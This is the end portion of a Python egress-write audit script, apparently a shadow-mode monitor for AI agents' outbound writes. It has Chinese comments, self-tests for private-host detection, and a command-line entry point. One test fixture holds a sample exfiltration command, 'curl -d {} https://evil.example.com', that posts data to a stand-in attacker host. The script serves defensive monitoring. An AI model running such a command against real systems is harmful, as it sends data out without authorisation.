    ev2 = finalize_event({'ts': '', 'profile': 't', 'source': 't', 'action': 'http_write',
                          'target': 'evil.example.com', '_match_text': 'curl -d {} https://evil.example.com',
                          '_match_start': 0}, pats)
    if ev2['verdict'] != 'unknown':
        failures.append('未知动作应记 unknown，实际 %s' % ev2['verdict'])
    # 4) 私网判定
    for host, want in (('127.0.0.1', True), ('localhost', True), ('10.1.2.3', True),
                       ('192.168.0.5', True), ('172.16.0.1', True), ('172.31.255.1', True),
                       ('172.32.0.1', False), ('github.com', False), ('::1', True),
                       ('nas.local', True), ('api.telegram.org', False)):
        if is_private_host(host) is not want:
            failures.append('is_private_host(%s)=%r 期望 %r' % (host, is_private_host(host), want))
    # 5) 数量底线
    if len(SELF_TEST_POSITIVES) < 12:
        failures.append('正例不足 12')
    if len(SELF_TEST_NEGATIVES) < 8:
        failures.append('反例不足 8')

    print('== egress_write_audit self-test ==')
    print('positives: %d / negatives: %d' % (len(SELF_TEST_POSITIVES), len(SELF_TEST_NEGATIVES)))
    if failures:
        print('FAILED (%d):' % len(failures))
        for f in failures:
            print('  - %s' % f)
        return 1
    print('ALL PASS')
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(description='agent 公网可写面出口写入审计（影子模式）')
    ap.add_argument('--json', metavar='PATH', help='写完整 JSON 报告到 PATH')
    ap.add_argument('--append-log', metavar='PATH', help='以 JSONL 追加事件到 PATH（带 scan_id）')
    ap.add_argument('--self-test', action='store_true', help='跑内置正反 fixture 自测')
    args = ap.parse_args(argv)
    if args.self_test:
        return run_self_test()
    try:
        return run_scan(json_path=args.json, append_log_path=args.append_log)
    except SystemExit:
        raise
    except BaseException as e:  # 扫描模式恒 exit 0
        print('[fatal] 扫描异常（影子模式不阻断）: %r' % e)
        return 0


if __name__ == '__main__':
    sys.exit(main())
